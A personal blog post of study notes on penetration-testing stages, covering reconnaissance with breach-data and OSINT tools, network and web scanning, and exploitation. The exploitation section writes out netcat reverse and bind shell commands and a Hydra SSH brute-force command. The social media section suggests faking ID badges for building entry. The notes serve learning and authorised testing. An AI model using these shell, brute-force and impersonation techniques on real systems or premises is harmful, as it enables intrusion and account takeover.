---
layout: single
title: "Stages in a Penetration Test"
tags: ["Cybersecurity"]
---
These notes capture what I learned about the stages of penetration testing, particularly reconnaissance and enumeration.

# Overview
  This post goes through the four main stages of penetration testing mainly focussing on the reconnaissance and enumeration sections. 

## Reconnaissance 
  This is the first stage when penetration testing and is extremely important for understanding who you are going to be trying to break into. Whilst this stage is not as relevant when doing HackTheBox machines, it is still important to know what tools may be available to you and how you can use them.
  
  It is important during the entire reconnaissance stage but also throughout the whole process to document what you find and what you have done so that you can go back and view it. It will also be necessary when writing up a report during a professional penetration test. 
  
  Before going into tools reconnaissance involves it's important to understand that reconnaissance can be both physical and virtual.
  
###   Physical
  * Location Information (building layout, badge reader areas)
  * Job Information (Employees, names, titles, phone numbers)
  
###   Virtual
  * Target Validation (WHOIS, nslookup, dnsrecon)
  * Finding Subdomains (nmap, Sublist3r, dig)
  * Fingerprinting (nmap, wappalyzer, whatweb, builtwith, netcat)
  * Data Breaches (HaveIBeenPwned, Breash-Parse, WeLeakInfo)
  This post will only go into the virtual side of reconnaissance however the is still a lot you can do physically like social engineering.

### Reconnaissance Tools
#### Hunter.io
  Hunter.io is a website that can show you lots of employee information like first and last names, email addresses and sometimes job titles and phone numbers.
  It will show you sources for where the information has come from and is useful for identifying what the naming convention for emails might be as well as possible emails you can use with password spraying to get into an account.
  
#### Breach-Parse
  Breach-Parse is a tool that compiles thousands of breached emails and passwords which you can search through based on certain parameters.
  Can be ran as simple as 
  
  ```
  ./breach-parse.sh @company.com
  ```
  
  This command will search for all emails that contain @company.com in them.
  
#### WeLeakInfo
  This website will cost 2$ per use however it is incredibly useful as is compiles billions of breached records.
  This can be used to find more company information however can also be used to input hashes in case the hash has been cracked already by someone else.
  
#### TheHarvester
  This tool can find more useful information including sub domains as well as email addresses that we might have not already been found.
  You can execute this program with 
  
  ```
  theharvester -d company.com -l 500 -b google
  ```
  
  * -l limits the results to 500
  * -b will select google as the data source
  
#### OWASP Amass
  This tool is used to find subdomains in website.
  A typical command for this may look like 
  
  ```
  amass enum -v -src -ip -brute -min-for-recursive 2 -d company.com
  ```
  
  * -src will print data sources for the discovered names
  * -ip will show IP addresses for the discovered names
  * -brute will perform brute force subdomain enumeration
  * -min-for-recursive 2 will ensure that the bruteforcing will only occur when a minimum of 2 labels are found
  
  Alternatively you could also use Sublist3r and Tomnomnom httprobe for this task.
  
#### Wappalyzer Extension
  This extension can be added to your browser and will attempt to gather information about the webpage such as the CMS, programming language and version numbers.
  All you need to do is run it on any website you want to get information from.
  
  You can also find out information like this using websites like builtwith.com and whatweb.
  
#### Burpsuite
  Burpsuite is a powerful tool that can be used for intercepting a websites request. 
  
  ```
  https://support.portswigger.net/customer/portal/articles/1783066-configuring-firefox-to-work-with-burp
  ```
  
  This website will guide you through how to allow burpsuite to intercept the traffic on your browser however I would recommend getting the foxyproxy extension to allow you to swap profiles easily based on when you need to use burpsuite. 
  You can see a guide for setting that up here
  
  ```
  https://null-byte.wonderhowto.com/how-to/use-burp-foxyproxy-easily-switch-between-proxy-settings-0196630/
  ```
  
  Once setup burpsuite will allow you to intercept and monitor the traffic on a webpage which may get you some useful information that you could use.
  
#### Using google effectively
  It is important to understand how to google effectively to find the information you need. For example when looking at a company you may only want to find webpages that are owned by the company rather than news sites and other pages that are irrelevant.
   An example would be to search
   ```
   site:company.com -www
   ``` 
   This will only find websites that contain company.com in them and use www
   
#### Social Media
  It is also important to utilise social media to find out further information about who you are going to be trying to hack into. Pictures can be particularly useful as they can sometimes show you what ID carts look like at that company which could allow you to make a passable fake to get into a building. It can also allow you to farmiliarise yourself with what some staff look like and the layout of a buildng from the inside.
  
## Scanning and Enumeration
  When starting a penetration test it's always a good idea to have the scans running straight away. Despite being the second step in the process these scans can often take a long time so it is a waste to only start them once all of your reconnaissance is done.
  
### Scanning and Enumeration Tools
#### Machine Detection on a Network
  You can use netdiscover for this task. This run as simply as 
  
  ```
  netdiscover -r <ip>/<subnetMask>
  ```
  
  You can change the subnetMask based on what you want to scan however the default should be 24.

#### Nmap
  I like to run 2 scans when using nmap.
  Quick Scan - nmap -sC -sV -oA /nmap <ip>
  Long Scan - nmap -sC -sV -O -p- -Pn --script="safe" <ip>
  You can see a more indepth guide about these particular scans here
  
  ```
  https://s4mj.github.io/2020-01-11-Basic-NMAP-Scans/
  ```
  
  In addition some more useful scanning options include
  * -sU is for a UDP scan
  * -T4 is for setting the speed with T1 being slow and harder to detect and T5 being quick but easily detectable
  * -p is for specifying ports
  * -A contains a collection of options that includes OS detection, version detection, script scanning and traceroute.
  * -sS is for stealth scan

#### Nikto
  Nikto is a tool used for web app enumeration. It will attempt to find a vulnerability which can be exploited.
  A basic nikto scan is 
  
  ```
  nikto -h http://<ip>
  ```
  
  You can also choose to add 
  ```
  -ssl
  ``` 
  on the end if you know that it is an SSL website.
  
#### Dirbuster
  Dirbuster is a tool used for enumerating directories and files of a website. 
  To use dirbuster you first need to enter the target webpage which should look something like 
  
  ```
  http://<ip>:<port>
  ```
  
  This is the webpage that dirbuster is going to enumerate.
  You should then select the option to make dirbuster run faster which will result in results faster by increasing the threads.
  As this is a bruteforce directory and file finder you need to use a wordlist in order to find anything. I would recommend the medium directories wordlist that comes with dirbuster and can be found at 
  ```
  /usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt
  ``` 
  
  You can then select a few more options at the bottom of the page however I usually just leave them alone.
  
  Alternatively you can also perform this task using tools like DIRB, wfuzz and dirsearch.
  
#### smbclient
  smbclient is a tool used for enumerating smb by attempting to connect to the fileshare with annonymous access.
  this can be run with 
  
  ```
  smbclient -L \\\\<ip>\\
  ```
  
  If this gets you some results then you can then run it again using 
  
  ```
  smbclient \\\\<ip>\\<group>
  ```

#### Masscan
  Masscan is a TCP port scanner and is similar to nmap but may still yield some more useful results. 
  While it does a lot of the same things it is often much faster than nmap. 
  Herer is a common example for scanning ports 80, 443 and 8080 on all ip addresses on a network.
  
  ```
  masscan <ip>/<subnetMask> -p80,443,8080 ––rate 1000000
  ```
  
  You could also scan it for all ports if you wanted to with
  
  ```
  masscan <ip>/<subnetMask> -p0-65535 --rate 1000000
  ```
  
  You can find more masscan information at 
  
  ```
  https://github.com/robertdavidgraham/masscan
  ```
  
#### Nessus
  Install nessus with the following steps 
  * Download the 64bit debian version for kali
  * dpkg -i NessusDownload
  * /etc/init.d/nessusd start
  * Follow the steps online and let it compile the plugins
  
  Nessus is used to scan a network to discover more information about it. 
  A basic scan is for when you start a new test.
  Click new scan and you can fill in the field for IP, you should also set port scan to all ports in the discovery section and make the scan type "known web vulnerabilities."
  
### Exploitation
  The exploitation stage is where you try to enter the system. You have done all the planning and enumeration and now know how you need to get in. 
  
  How you get in will vary a lot however there are some basics that everyone should know regarding this stage.
#### Staged vs Non-Staged Payloads
  A staged payload is one inwhich the payload is sent in stages.
  This makes it less stable however it may work etter than a Non-Staged payload in some applications. 
  You can tell a payload is staged as it will be set out in metasploit like meterpreter/reverse_tcp.
  
  A non-staged payload is where the exploit shellcode is sent all at once. 
  It wont always work when you are sending that much at once which is why staged payloads exist. 
  A non-staged payload in metasploit will look like meterpreter_reverse_tcp
  
#### Reverse Shell vs Bind Shell
  A reverse shell is the most common shell and is when the victim machine connects to your local machine. 
  This can be done through linux using netcat where a listener is setup on the local machine and then the shell is sent to it from the victim.
  This can be done with the commands
  
  ```
  nc <LocalIP> <port> -e /bin/bash (command.exe for windows)
  nc -nlvp <port>
  ```
  
  A bind shell is when the local host opens a port on the victim with
  
  ```
  nc <VictimIP> <port>
  nc -nlvp <port> -e /bin/bash (command.exe for windows)
  ```
  
#### Brute Force Attacks
##### Hydra
  Hydra is a tool often used for bruteforcing usernames and passwords on a victim machine.
  Can do this with 
  
  ```
  hydra -l root -P <PasswordList> ssh://<VictimIP>:<Port> -t 4 -V
  ```
  
  * -l means the bruteforce will use a specific username
  * -L means that the bruteforce will use a list of usernames
  * -p means the bruteforce will use a specific password
  * -P means that the bruteforce will use a list of passwords
  * -V means that the output will be verbose
  
##### Password Spraying
  Password spraying is when you use a small number of common passwords on a large number of account usernames on the victim machine. Essentially as the name suggests it is spraying passwords at the accounts to see what sticks.
  You can do this using burpsuite on a log on page and a detailed guide on how to do this can be found here 
  
  ```
  https://support.portswigger.net/customer/portal/articles/1964020-using-burp-to-brute-force-a-login-page
  ```
  
### Documentation and Write Ups
  Documentation during the process is very important to allow you to see what you have already done so you arent repeating your tasks but also so that you can look back at it in case you need to know something. 
  In addition, it helps for when you do a final write up of what you did so that you make sure you aren't forgetting anything that you need to include. 
  You should try to take screenshots of what you do and the important commands and results such as nmap scans, web pages you may find on ports or exploits you use.

  When writing the final write up there are a few important things to consider. 
  You should try to aim to make the writeup such that a person with limited experience could replicate it. You should include your screenshots as well so that the person can verify that they are doing it all correctly. The writing should be clear and concise so that it is easily understandable. 
  For a professional report you should also provide suggestions for how vulnerabilities can be fixed to prevent the same exploits from occurring. 
